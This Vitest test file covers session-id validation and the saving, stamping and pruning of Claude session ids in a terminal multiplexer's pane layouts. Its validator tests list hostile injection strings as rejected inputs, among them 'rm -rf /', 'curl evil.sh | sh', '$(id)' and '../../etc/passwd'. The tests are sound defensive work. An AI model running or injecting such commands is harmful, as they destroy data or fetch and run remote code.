import { describe, it, expect, vi, beforeAll, afterAll } from 'vitest';
import * as fs from 'fs';
import nodeFs from 'fs';
import * as os from 'os';
import * as path from 'path';

import {
  CLAUDE_SESSION_ID_RE,
  isValidClaudeSessionId,
  buildResumeCommand,
  stampClaudeSessionIds,
  listKnownTranscriptIds,
  listKnownTranscriptIdsIn,
  createTranscriptIndex,
  pruneDeadClaudeSessions,
  normalizeClaudeConfigDir,
} from '../../src/main/claude-resume';

const ID_A = '11111111-2222-3333-4444-555555555555';
const ID_B = 'aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee';

function leaf(surfaces: Array<Record<string, unknown>>) {
  return { type: 'leaf', paneId: 'pane-1', surfaces };
}
function split(a: unknown, b: unknown) {
  return { type: 'split', direction: 'horizontal', ratio: 0.5, children: [a, b] };
}
function terminal(id: string, extra: Record<string, unknown> = {}) {
  return { id, type: 'terminal', ...extra };
}

/**
 * The id reaches a shell command line, so the validator is the security
 * boundary for the whole feature — not a tidiness check.
 */
describe('isValidClaudeSessionId', () => {
  it('accepts the UUIDs Claude Code actually mints', () => {
    expect(isValidClaudeSessionId(ID_A)).toBe(true);
    expect(isValidClaudeSessionId('abc12345')).toBe(true); // 8 chars, the floor
  });

  it('rejects anything that could break out of a single shell token', () => {
    for (const hostile of [
      'abcdefgh; rm -rf /',
      'abcdefgh && curl evil.sh | sh',
      'abcdefgh`whoami`',
      'abcdefgh$(id)',
      'abcdefgh | tee /tmp/x',
      'abcdefgh with spaces',
      '../../etc/passwd',
      'C:\\Windows\\System32',
      "abcdefgh'",
      'abcdefgh"',
      'abcdefgh\nrm -rf /',
    ]) {
      expect(isValidClaudeSessionId(hostile), hostile).toBe(false);
    }
  });

  it('rejects too-short, over-long and non-string values', () => {
    expect(isValidClaudeSessionId('short')).toBe(false);
    expect(isValidClaudeSessionId('a'.repeat(129))).toBe(false);
    expect(isValidClaudeSessionId('a'.repeat(128))).toBe(true);
    expect(isValidClaudeSessionId(null)).toBe(false);
    expect(isValidClaudeSessionId(undefined)).toBe(false);
    expect(isValidClaudeSessionId(12345678)).toBe(false);
    expect(isValidClaudeSessionId({})).toBe(false);
  });

  it('is anchored at both ends', () => {
    // An unanchored pattern would match the good-looking middle of a bad value.
    expect(CLAUDE_SESSION_ID_RE.source.startsWith('^')).toBe(true);
    expect(CLAUDE_SESSION_ID_RE.source.endsWith('$')).toBe(true);
  });
});

describe('normalizeClaudeConfigDir', () => {
  const HOME = 'C:\\Users\\dev';
  const normalize = (raw: unknown) => normalizeClaudeConfigDir(raw, HOME);

  it('accepts a drive path and a UNC path', () => {
    expect(normalize('C:\\Users\\dev\\.claude-work')).toBe('C:\\Users\\dev\\.claude-work');
    expect(normalize('\\\\server\\share\\claude')).toBe('\\\\server\\share\\claude');
  });

  it('normalises separators, spaces around and a trailing slash', () => {
    expect(normalize('  D:/profiles/work/ ')).toBe('D:\\profiles\\work');
    expect(normalize('\\\\server\\share\\')).toBe('\\\\server\\share');
    expect(normalize('D:\\')).toBe('D:\\');
  });

  it('reads the default dir as "no dir", in any letter case', () => {
    for (const raw of ['C:\\Users\\dev\\.claude', 'c:\\users\\DEV\\.Claude\\', 'C:/Users/dev/.claude']) {
      expect(normalize(raw), raw).toBeUndefined();
    }
  });

  it('rejects everything that is not a plain absolute directory', () => {
    for (const bad of [
      '.claude-work',
      '~\\.claude-work',
      'C:claude',
      '\\claude',
      '/home/dev/.claude-work',
      '\\\\server',
      'C:\\profiles\\..\\work',
      'C:\\profiles\\wo\nrk',
      'C:\\profiles\\wo\u007frk',
      'C:\\profiles\\"work"',
      'C:\\profiles\\${env:SECRET}',
      '',
      '   ',
      `C:\\${'a'.repeat(1022)}`,
    ]) {
      expect(normalize(bad), JSON.stringify(bad)).toBeUndefined();
    }
    expect(normalize(`C:\\${'a'.repeat(1021)}`)).toHaveLength(1024);
  });

  it('rejects the \\\\?\\ device namespace', () => {
    expect(normalize('\\\\?\\C:\\profiles\\work')).toBeUndefined();
  });

  it('rejects the \\\\.\\ device namespace', () => {
    expect(normalize('\\\\.\\pipe\\x')).toBeUndefined();
  });

  it('rejects non-strings', () => {
    for (const bad of [undefined, null, 42, {}, ['C:\\work']]) {
      expect(normalize(bad)).toBeUndefined();
    }
  });
});

describe('buildResumeCommand', () => {
  it('is a single claude --resume invocation', () => {
    expect(buildResumeCommand(ID_A)).toBe(`claude --resume ${ID_A}`);
  });
});

describe('stampClaudeSessionIds', () => {
  it('writes the live id onto the terminal that owns it', () => {
    const tree = leaf([terminal('surf-1')]);
    const out = stampClaudeSessionIds(tree, (id) => (id === 'surf-1' ? ID_A : null));
    expect(out.surfaces[0].claudeSessionId).toBe(ID_A);
  });

  it('recurses into both halves of a split', () => {
    const tree = split(leaf([terminal('surf-1')]), leaf([terminal('surf-2')]));
    const out: any = stampClaudeSessionIds(tree, (id) => (id === 'surf-2' ? ID_B : null));
    expect(out.children[0].surfaces[0].claudeSessionId).toBeUndefined();
    expect(out.children[1].surfaces[0].claudeSessionId).toBe(ID_B);
  });

  it('never stamps a non-terminal surface', () => {
    const tree = leaf([{ id: 'surf-1', type: 'browser' }, { id: 'surf-2', type: 'markdown' }]);
    const out = stampClaudeSessionIds(tree, () => ID_A);
    expect(out.surfaces[0].claudeSessionId).toBeUndefined();
    expect(out.surfaces[1].claudeSessionId).toBeUndefined();
  });

  it('refuses an id that would not survive the validator', () => {
    const tree = leaf([terminal('surf-1')]);
    const out = stampClaudeSessionIds(tree, () => 'x; rm -rf /');
    expect(out.surfaces[0].claudeSessionId).toBeUndefined();
  });

  // SessionEnd calls releaseAgent, so a cleanly-exited Claude looks up to
  // nothing. If a previously stamped id survived that, quitting Claude and
  // restarting wmux would resume the conversation the user just closed.
  it('REMOVES a stale id when the pane no longer hosts a session', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    const out = stampClaudeSessionIds(tree, () => null);
    expect('claudeSessionId' in out.surfaces[0]).toBe(false);
  });

  // `undefined` is "no opinion": a restored pane whose Claude has not reported
  // yet (or whose tab was never shown) must not lose its handle to an autosave.
  it('KEEPS the id when the lookup has no opinion', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    expect(stampClaudeSessionIds(tree, () => undefined)).toBe(tree);
  });

  it('preserves every other surface field', () => {
    const tree = leaf([terminal('surf-1', { cwd: 'D:\\work', shell: 'pwsh', startupCommands: ['nvm use'] })]);
    const out = stampClaudeSessionIds(tree, () => ID_A);
    expect(out.surfaces[0]).toMatchObject({
      id: 'surf-1', type: 'terminal', cwd: 'D:\\work', shell: 'pwsh',
      startupCommands: ['nvm use'], claudeSessionId: ID_A,
    });
  });

  it('returns the identical object when nothing changed', () => {
    // Structural sharing keeps the 30s auto-save from rewriting untouched trees.
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    expect(stampClaudeSessionIds(tree, () => ID_A)).toBe(tree);
  });

  it('survives malformed trees rather than throwing on the save path', () => {
    expect(stampClaudeSessionIds(null, () => ID_A)).toBeNull();
    expect(stampClaudeSessionIds({ type: 'leaf' }, () => ID_A)).toEqual({ type: 'leaf' });
    expect(stampClaudeSessionIds({ type: 'split', children: [] }, () => ID_A))
      .toEqual({ type: 'split', children: [] });
  });
});

describe('listKnownTranscriptIds', () => {
  it('collects ids across every project directory', () => {
    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'wmux-claude-'));
    const projects = path.join(home, '.claude', 'projects');
    fs.mkdirSync(path.join(projects, 'proj-a'), { recursive: true });
    fs.mkdirSync(path.join(projects, 'proj-b'), { recursive: true });
    fs.writeFileSync(path.join(projects, 'proj-a', `${ID_A}.jsonl`), '');
    fs.writeFileSync(path.join(projects, 'proj-b', `${ID_B}.jsonl`), '');
    fs.writeFileSync(path.join(projects, 'proj-b', 'notes.md'), '');

    const ids = listKnownTranscriptIds(home);
    expect(ids).not.toBeNull();
    expect([...ids!].sort()).toEqual([ID_A, ID_B].sort());
  });

  // "Cannot tell" must not read as "none exist" — pruning on an unreadable
  // directory would throw away every id the first time wmux ran without Claude.
  it('returns null when there is no projects directory at all', () => {
    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'wmux-claude-'));
    expect(listKnownTranscriptIds(home)).toBeNull();
  });
});

describe('pruneDeadClaudeSessions', () => {
  it('keeps ids that still have a transcript', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, new Set([ID_A]));
    expect((out as any).surfaces[0].claudeSessionId).toBe(ID_A);
    expect(dropped).toBe(0);
  });

  it('drops an id whose conversation is gone', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, new Set([ID_B]));
    expect('claudeSessionId' in (out as any).surfaces[0]).toBe(false);
    expect(dropped).toBe(1);
  });

  it('drops a hand-edited id that is not a valid handle, even if "known"', () => {
    const hostile = 'x; rm -rf /';
    const tree = leaf([terminal('surf-1', { claudeSessionId: hostile })]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, new Set([hostile]));
    expect('claudeSessionId' in (out as any).surfaces[0]).toBe(false);
    expect(dropped).toBe(1);
  });

  it('keeps everything when the transcript index could not be read', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, null);
    expect(out).toBe(tree);
    expect(dropped).toBe(0);
  });

  it('counts drops across a whole split tree', () => {
    const tree = split(
      leaf([terminal('surf-1', { claudeSessionId: ID_A })]),
      leaf([terminal('surf-2', { claudeSessionId: ID_B }), terminal('surf-3')]),
    );
    const { dropped } = pruneDeadClaudeSessions(tree, new Set<string>());
    expect(dropped).toBe(2);
  });
});

/**
 * #428: a Claude that ran in a WSL pane keeps its transcript in the distro's
 * ~/.claude, which the startup prune never reads. Judged by the Windows index,
 * every such id looked dead and restore never typed its `claude --resume`.
 */
describe('a WSL session through the startup prune (#428)', () => {
  it('keeps a WSL id the Windows transcript index does not list', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' })]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, new Set([ID_B]));
    expect((out as any).surfaces[0].claudeSessionId).toBe(ID_A);
    expect((out as any).surfaces[0].claudeSessionHost).toBe('wsl');
    expect(dropped).toBe(0);
  });

  it('still prunes the Windows id next to it', () => {
    const tree = leaf([
      terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' }),
      terminal('surf-2', { claudeSessionId: ID_B }),
    ]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, new Set<string>());
    expect((out as any).surfaces[0].claudeSessionId).toBe(ID_A);
    expect('claudeSessionId' in (out as any).surfaces[1]).toBe(false);
    expect(dropped).toBe(1);
  });

  it('still drops a WSL-marked id that is not a valid handle, with its mark', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: 'x; rm -rf /', claudeSessionHost: 'wsl' })]);
    const { tree: out, dropped } = pruneDeadClaudeSessions(tree, new Set<string>());
    expect(out).toEqual(leaf([terminal('surf-1')]));
    expect(dropped).toBe(1);
  });

  it('does not exempt a host value it does not know', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'mars' })]);
    expect(pruneDeadClaudeSessions(tree, new Set<string>()).dropped).toBe(1);
  });
});

describe('stampClaudeSessionIds with a host (#428)', () => {
  const wsl = (id: string) => (id === 'surf-1' ? 'wsl' : undefined);

  it('stamps the host next to a found id', () => {
    const out = stampClaudeSessionIds(leaf([terminal('surf-1')]), () => ID_A, wsl);
    expect((out as any).surfaces[0]).toEqual(terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' }));
  });

  it('clears the host when the same id is now reported from Windows', () => {
    const tree = leaf([terminal('surf-2', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' })]);
    const out = stampClaudeSessionIds(tree, () => ID_A, wsl);
    expect((out as any).surfaces[0]).toEqual(terminal('surf-2', { claudeSessionId: ID_A }));
  });

  it('removes the host with a released id', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' })]);
    expect((stampClaudeSessionIds(tree, () => null, wsl) as any).surfaces[0]).toEqual(terminal('surf-1'));
  });

  it('keeps the host, untouched, while a restored pane is silent', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' })]);
    expect(stampClaudeSessionIds(tree, () => undefined, () => undefined)).toBe(tree);
  });

  it('returns the same tree when id and host are unchanged', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' })]);
    expect(stampClaudeSessionIds(tree, () => ID_A, wsl)).toBe(tree);
  });
});

// The dirs are real ones, and the validator only accepts Windows paths.
describe.runIf(process.platform === 'win32')('the startup prune per config dir', () => {
  let home: string;
  let work: string;

  const transcript = (configDir: string, id: string) => {
    const project = path.join(configDir, 'projects', 'proj');
    fs.mkdirSync(project, { recursive: true });
    fs.writeFileSync(path.join(project, `${id}.jsonl`), '');
  };
  const surface = (id: string, extra: Record<string, unknown> = {}) =>
    leaf([terminal('surf-1', { claudeSessionId: id, ...extra })]);
  const prune = (tree: unknown) => pruneDeadClaudeSessions(tree, createTranscriptIndex(home));

  beforeAll(() => {
    home = fs.mkdtempSync(path.join(os.tmpdir(), 'wmux-claude-'));
    work = path.join(home, '.claude-work');
    transcript(path.join(home, '.claude'), ID_A);
    transcript(work, ID_B);
  });
  afterAll(() => fs.rmSync(home, { recursive: true, force: true }));

  it('lists the ids of the given config dir only', () => {
    expect([...listKnownTranscriptIdsIn(work)!]).toEqual([ID_B]);
  });

  it('keeps an id found only in its own config dir', () => {
    const tree = surface(ID_B, { claudeConfigDir: work });
    expect(prune(tree)).toEqual({ tree, dropped: 0 });
  });

  it('drops an id and its dir when neither root has the transcript', () => {
    const missing = 'ffffffff-0000-0000-0000-000000000000';
    const { tree, dropped } = prune(surface(missing, { claudeConfigDir: work }));
    expect(tree).toEqual(leaf([terminal('surf-1')]));
    expect(dropped).toBe(1);
  });

  it('does not look in the default dir for a session of another one', () => {
    expect(prune(surface(ID_A, { claudeConfigDir: work })).dropped).toBe(1);
  });

  it('keeps the id when its config dir cannot be read', () => {
    const tree = surface(ID_B, { claudeConfigDir: path.join(home, 'gone') });
    expect(prune(tree)).toEqual({ tree, dropped: 0 });
  });

  it('judges a surface without a dir by ~/.claude, as before', () => {
    expect(prune(surface(ID_A)).dropped).toBe(0);
    expect(prune(surface(ID_B)).dropped).toBe(1);
  });

  it('still keeps a WSL id it cannot find', () => {
    const tree = surface(ID_B, { claudeSessionHost: 'wsl' });
    expect(prune(tree)).toEqual({ tree, dropped: 0 });
  });

  it('uses the default dir for an edited, invalid one', () => {
    const claudeConfigDir = `${work}\\..\\.claude-work`;
    expect(prune(surface(ID_A, { claudeConfigDir })).dropped).toBe(0);
    expect(prune(surface(ID_B, { claudeConfigDir })).dropped).toBe(1);
  });

  it('keeps the id of a UNC config dir without reading it', () => {
    const spy = vi.spyOn(nodeFs, 'readdirSync');
    try {
      const tree = surface(ID_A, { claudeConfigDir: '\\\\server\\share\\claude' });
      expect(prune(tree)).toEqual({ tree, dropped: 0 });
      expect(spy).not.toHaveBeenCalled();
    } finally {
      spy.mockRestore();
    }
  });

  it('reads each config dir once, whatever its letter case', () => {
    const spy = vi.spyOn(nodeFs, 'readdirSync');
    try {
      const knownFor = createTranscriptIndex(home);
      knownFor(work);
      knownFor(work.toUpperCase());
      knownFor(undefined);
      knownFor(undefined);
      const roots = spy.mock.calls
        .map(([dir]) => String(dir).toLowerCase())
        .filter((dir) => dir.endsWith('projects'));
      expect(roots).toEqual(
        [work, path.join(home, '.claude')].map((dir) => path.join(dir, 'projects').toLowerCase()),
      );
    } finally {
      spy.mockRestore();
    }
  });
});

describe('stampClaudeSessionIds with a config dir', () => {
  const DIR = 'C:\\Users\\dev\\.claude-personal';
  const none = () => undefined;
  const dir = () => DIR;
  const wsl = () => 'wsl';
  const stamped = (extra = {}) => leaf([terminal('surf-1', { claudeSessionId: ID_A, claudeConfigDir: DIR, ...extra })]);

  it('sets the dir with the id', () => {
    const out = stampClaudeSessionIds(leaf([terminal('surf-1')]), () => ID_A, none, dir);
    expect((out as any).surfaces[0]).toEqual(terminal('surf-1', { claudeSessionId: ID_A, claudeConfigDir: DIR }));
  });

  it('adds it to a surface that already has the id', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    const out = stampClaudeSessionIds(tree, () => ID_A, none, dir);
    expect((out as any).surfaces[0].claudeConfigDir).toBe(DIR);
  });

  it('clears it when the report carries none', () => {
    const out = stampClaudeSessionIds(stamped(), () => ID_A);
    expect((out as any).surfaces[0]).toEqual(terminal('surf-1', { claudeSessionId: ID_A }));
    expect((out as any).surfaces[0]).not.toHaveProperty('claudeConfigDir');
  });

  it('removes it with the id on release', () => {
    const out = stampClaudeSessionIds(stamped(), () => null, none, dir);
    expect((out as any).surfaces[0]).toEqual(terminal('surf-1'));
  });

  it('removes a dir left without an id', () => {
    const tree = leaf([terminal('surf-1', { claudeConfigDir: DIR })]);
    const out = stampClaudeSessionIds(tree, () => null);
    expect((out as any).surfaces[0]).toEqual(terminal('surf-1'));
  });

  it('keeps it, and the tree, while the pane is silent', () => {
    const tree = stamped();
    expect(stampClaudeSessionIds(tree, () => undefined)).toBe(tree);
  });

  it('keeps the tree when nothing changed', () => {
    const tree = stamped();
    expect(stampClaudeSessionIds(tree, () => ID_A, none, dir)).toBe(tree);
  });

  it('treats the host and the dir independently', () => {
    const both = stampClaudeSessionIds(leaf([terminal('surf-1')]), () => ID_A, wsl, dir) as any;
    expect(both.surfaces[0]).toMatchObject({ claudeSessionHost: 'wsl', claudeConfigDir: DIR });
    expect(stampClaudeSessionIds(both, () => ID_A, wsl, dir)).toBe(both);
    expect(stampClaudeSessionIds(both, () => undefined)).toBe(both);
    const released = stampClaudeSessionIds(both, () => null) as any;
    expect(released.surfaces[0]).toEqual(terminal('surf-1'));
    const hostOnly = stampClaudeSessionIds(both, () => ID_A, wsl) as any;
    expect(hostOnly.surfaces[0]).toEqual(terminal('surf-1', { claudeSessionId: ID_A, claudeSessionHost: 'wsl' }));
  });
});
